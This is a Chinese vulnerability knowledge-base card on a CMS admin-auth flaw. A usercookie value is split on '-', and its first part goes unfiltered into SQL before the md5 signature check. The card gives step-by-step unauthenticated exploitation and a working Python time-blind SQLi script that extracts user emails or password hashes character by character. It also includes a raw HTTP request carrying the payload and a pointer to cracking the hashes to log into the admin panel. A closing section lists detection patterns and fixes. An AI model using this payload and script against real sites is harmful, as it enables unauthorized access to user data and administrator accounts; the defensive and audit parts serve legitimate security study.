---
id: web-generic-sqli-usercookie-explode-userid-timeblind
title: 后台鉴权配置把 Cookie usercookie 按 - 分割取首段当 userid 直接拼 SQL：未登录即可用 if(substr(...,1,1)='a',sleep(3),sleep(0)) 时间盲注逐字符读用户表 email
type: scenario
domain: web
path: web/generic/sqli
technique: usercookie-explode-userid-timeblind-sqli
tags:
- php
- cms
- sqli
- cookie
- time-blind
- auth
- code-audit
cve: []
severity: high
confidence: high
affected_versions: v20180307（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:21:22+08:00'
  notes: '已对照原文及 img22 核对：usercookie 经 explode(-) 取首段为 userid 直接拼入 where id 查询、先查库后做 md5 比对、原文 Python 时间盲注脚本（if(substr(...),sleep(3),sleep(0)) #-123456）及后台入口均与原文一致；cookiesecret 以占位符隐藏；affected_versions=v20180307 来自原文明确审计版本，原文未给修复区间。'
url: /docs/web/generic/sqli/web-generic-sqli-usercookie-explode-userid-timeblind/
draft: false
kb_aliases:
- usercookie Cookie 注入
- Cookie 注入 后台鉴权
- explode 分割 userid 注入
- usercookie 时间盲注
- 管理员 Cookie 认证处 SQL 注入
- userid Cookie 注入
---

## 一句话结论

某建站 CMS 的后台公共鉴权配置 `common.inc2010.php` 从 `$_COOKIE['usercookie']` 取登录凭证，用 `explode("-", $usercookie)` 取第一段作为 `$userid` 直接拼进 `select * from zzz_user where id='$userid' order by id desc limit 1`（无任何过滤），查完库之后才做 `$userid.'-'.md5($userps.$cookiesecret)` 的比对。因此无需登录，把 `usercookie` 设为 `77' and if(substr((select email from zzz_user limit 0,1),1,1)='a',sleep(3),sleep(0)) #-123456`（`-123456` 只是给 explode 提供分隔符，`#` 之后全被 SQL 注释），SQL 先于 md5 校验执行，据响应是否超过 2 秒即可逐字符盲注出用户表的 email（或 `ps` 口令哈希）。

## 原理

- **Cookie 认证流程**（后台基础配置 `common.inc2010.php`）：
  ```php
  $cookiesecret = '<硬编码常量>';
  $usercookie = $_COOKIE['usercookie'];
  $useridarr = explode("-", $usercookie);
  $userid = $useridarr[0];
  $ss_98373 = "select * from ".TABLE_USER." where id='$userid' order by id desc limit 1";
  $rowweb = getrow($ss_98373);
  $logourl = '../mod_common/logout.php';
  if($rowweb=='no'){ jump($logourl); }
  else {
     $userps = $rowweb['ps'];
     $usercookiecompare = $userid.'-'.md5($userps.$cookiesecret);
     if($usercookiecompare<>$usercookie){ jump($logourl); }
  }
  ```
- **source**：`usercookie` 是客户端 Cookie，完全可控；`explode("-", $usercookie)[0]` 取第一个 `-` 之前的内容作为 `$userid`。
- **sink**：`$userid` 未做任何转义或类型转换，直接进入 `where id='$userid'`（单引号字符串上下文，表 `zzz_user`）；而且在 md5 比对之前就执行——即便随后 `$usercookiecompare<>$usercookie` 必然不相等跳转到 logout，注入语句已经执行，时间差可观测。
- **注入形态**：`usercookie=77' and if(substr((select email from zzz_user limit 0,1),1,1)='a',sleep(3),sleep(0)) #-123456`
  → explode 得 `$userid = "77' and if(...) #"`（`-123456` 被当作第二段丢弃）；SQL 变成
  `select * from zzz_user where id='77' and if(substr(...,1,1)='a',sleep(3),sleep(0)) #' order by id desc limit 1`。
  条件真延时 3 秒、假立即返回；前面的 `77` 只需是合法表达式开头（原文取 77），不要求该 id 真实存在。
- **Cookie 编码细节**：`#` 放进 Cookie 头时应写作 `%23`（原文用 Python `requests` 的 `cookies=` 传值）；`'`、空格、括号、逗号等按目标解析行为原样或 URL 编码均可。
- **为什么成立**：开发者把 Cookie 里自带的 `userid-md5(ps+secret)` 结构当成身份凭证，但解析出的 userid 未经参数化就进 SQL，且「先查库、后验签」的顺序把注入点暴露给了未登录者。

## 触发条件

- 目标为存在同款 `common.inc2010.php` 鉴权逻辑的建站 CMS（原文审计对象 v20180307）。
- 后台任意会包含该公共配置的入口可达（原文：`/<后台目录>/mod_common/mod_index.php?lang=cn`），无需登录态。
- MySQL；时间盲注无需回显。
- Cookie 值能原样传到 PHP。

## 利用步骤

1. 任选一个加载后台公共配置的 URL（原文用 `/mod_common/mod_index.php?lang=cn`）。
2. 携带 `Cookie: usercookie=77'` 观察响应差异（报错/跳转），确认 Cookie 值参与了 SQL。
3. 携带 `usercookie=77' and if(1=1,sleep(3),sleep(0)) #-123456`（`#` 写成 `%23`），响应 >2 秒即确认注入；`1=2` 时无延时。
4. 用 `substr((select email from zzz_user limit 0,1),<j>,1)='<c>'` 逐字符猜解（原文脚本：字符集 `string.lowercase`，每位耗时 >2 秒即命中，`range(1,6)` 取 5 位）；可换 `ascii(substr(...))<mid` 二分，或把子查询换成 `select ps from zzz_user ...` 取口令哈希。
5. 取到邮箱/哈希后，结合该 CMS 的弱哈希算法（PHP `crypt()` 固定 salt `00` 的 DES crypt 哈希，见关联卡）破解后登录后台。

## PoC

```python
# -*- coding: utf-8 -*-
import requests, time, string

url = "http://target/<后台目录>/mod_common/mod_index.php?lang=cn"
ans = ''
for j in range(1, 6):
    for c in string.ascii_lowercase:
        poc = "77' and if(substr((select email from zzz_user limit 0,1),%d,1)='%s',sleep(3),sleep(0)) #-123456" % (j, c)
        t = time.time()
        requests.get(url, cookies={"usercookie": poc})
        if time.time() - t > 2:
            ans += c
            print(ans)
            break
```

说明：原文脚本用 Python 2 的 `string.lowercase`，这里写为 `string.ascii_lowercase`；若 email 含数字/`@`/`.` 等需扩充字符集。HTTP 形态：

```http
GET /<后台目录>/mod_common/mod_index.php?lang=cn HTTP/1.1
Host: target
Cookie: usercookie=77'%20and%20if(substr((select%20email%20from%20zzz_user%20limit%200,1),1,1)='a',sleep(3),sleep(0))%20%23-123456
```

## 变体与关联

- 关联 `[[web-generic-sqli-http-header-injection]]`：Cookie 作为注入点的通用模式。
- 关联 `[[web-generic-sqli-phpcms962-member-auth-cookie-sqli]]`：cookie 鉴权解出未过滤 userid 进 SQL（需伪造加密 cookie）。
- 关联 `[[web-generic-sqli-stripsql-nbsp-blacklist-cookie-table-injection]]`：Cookie 登录参数引号注入 + `if(...,sleep(5),0)` 时间盲注。
- 关联 `[[web-generic-sqli-yunyecms-cookie-userid-forgery-frontend-injection]]`：加密 cookie userid 可伪造后拼 SQL。
- 关联 `[[web-generic-sqli-dotnet-usercookie-json-hashtable-initpwd]]`：.NET 的 UserCookie JSON 键值直拼 SQL。
- 关联 `[[web-generic-auth-php-crypt-salt-00-des-hash-crack]]`：本 CMS 口令哈希为 PHP crypt() 固定 salt 00 的 DES crypt，抓到 `ps` 后可离线还原明文。
- 变体：若 `explode` 用其他分隔符或取 `[1]` 段，注入位置随之调整；`where id='$userid'` 若改为无引号数字上下文则无需闭合引号。
- 边界：userid 做 `intval`、SQL 参数化、先验签再查库、或校验 Cookie 签名格式（如强匹配 `^\d+-[0-9a-f]{32}$`）后失效。

## 检测与防御

- 检测：Cookie `usercookie` 中出现 `'`、`if(`、`sleep(`、`substr(`、`#`/`%23`；后台入口对未登录请求响应时间呈 3 秒级双峰；`usercookie` 不符合 `<数字>-<32位md5>` 形态。
- 防御：`$userid = intval($useridarr[0])` 强类型；查库全部参数化；先验签（HMAC）再按 id 查询；Cookie 签名用服务端密钥且比对用 `hash_equals`；WAF 覆盖 Cookie 中的引号与注释符。
